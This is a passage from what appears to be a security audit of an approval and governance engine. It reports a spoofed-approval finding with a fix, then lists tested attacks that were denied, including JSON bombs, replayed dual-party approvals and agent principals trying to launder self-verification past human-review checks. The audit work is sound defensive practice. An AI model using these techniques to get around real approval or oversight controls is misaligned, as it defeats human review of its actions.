  - `stored approval: {'event_id': "{'spoof': 123}", 'seq': 21, 'subject': 'spec.free', 'decision': None, 'target_version': 1, 'cr_version': None, 'payload_hash': None, 'approved_targets': ['spec.free'], 'actor': 'human.admin', 'role': 'admin', 'principal_type': 'human', 'actor_assurance': 'token_bound', 'party': None}`
- **Suggested Fix:** In `_validate_boundary`, restrict top-level `event` keys to `{"type", "subject", "status", "payload", "event_id"}`, require `event["event_id"]` (when present and non-`None`) to satisfy `_exact_str`, reject duplicate `event_id`s in `approval.recorded`, and validate `payload["decision"]` against a closed set (`{"approved", "rejected"}`).

---

## What We Tried That Held Up

All of the following attack classes were actively tested against commit `eccf6ad` and were properly denied:

1. **Strict JSON boundary, node cap, and depth cap:**
   - Exponential DAG reference-doubling bomb (15 levels -> $2^{16}$ logical nodes): denied (`json_size_limit_exceeded`, 4,096 node cap held).
   - Nesting depth > 32 (`35` nested lists): denied (`json_depth_limit_exceeded`).
   - Python subclasses of `str` and `int`: denied (`non_json_type:MyStr`, `non_json_type:MyInt`).
   - Non-finite floats (`NaN`, `inf`, `-inf`), circular references, non-string dict keys: denied.
2. **`input_set` `extends` chains and cycles:**
   - 2-node cycle (`is.a -> is.b -> is.a`) on `input_set.promoted`: denied (`invalid_input_set_extends:is.a`).
   - Unknown parent in `extends`: denied (`invalid_input_set_extends:is.bad`).
   - `agent.worker` extending a parent `input_set` that overrides tier-protected / interface-controlled entities: denied (`human_reviewer_required_for_overrides`, `human_required_for_tier_override`, `dual_party_approval_required`).
3. **Batch ordering, single-use consumption, and mid-batch revocation:**
   - Replaying the same dual-party approvals twice in `decide_batch`: denied at step 3 (`batch[3]:dual_party_approval_required`).
   - Revoking an approver (`principal.revoked`) mid-batch after they recorded an approval but before the mutation event: denied at step 3 (`batch[3]:dual_party_approval_required`).
4. **Normal agent self-verification laundering:**
   - `agent.reviewer` edits `spec.free`, `agent.worker` edits `spec.free`, then `agent.reviewer` attempts `status.changed` -> `Verified`: denied (`agent_self_verification_forbidden:spec.free:agent.reviewer`).
5. **Reserved subjects, baseline/input-set immutability, and candidate-wrapping guards:**
   - Creating `policy.authority` as an entity: denied (`reserved_subject:policy.authority`).
   - Overwriting existing `input_set` (`is.base`) or existing `baseline` (`bl.1`): denied (`input_set_already_exists`, `baseline_already_exists`).
   - Candidate-wrapping a tier key (`governance_tier`) or injecting pre-wrapped `{"governing_value": ..., "candidates": ...}` dicts: denied (`tier_key_candidate_forbidden`, `prewrapped_candidate_forbidden`).
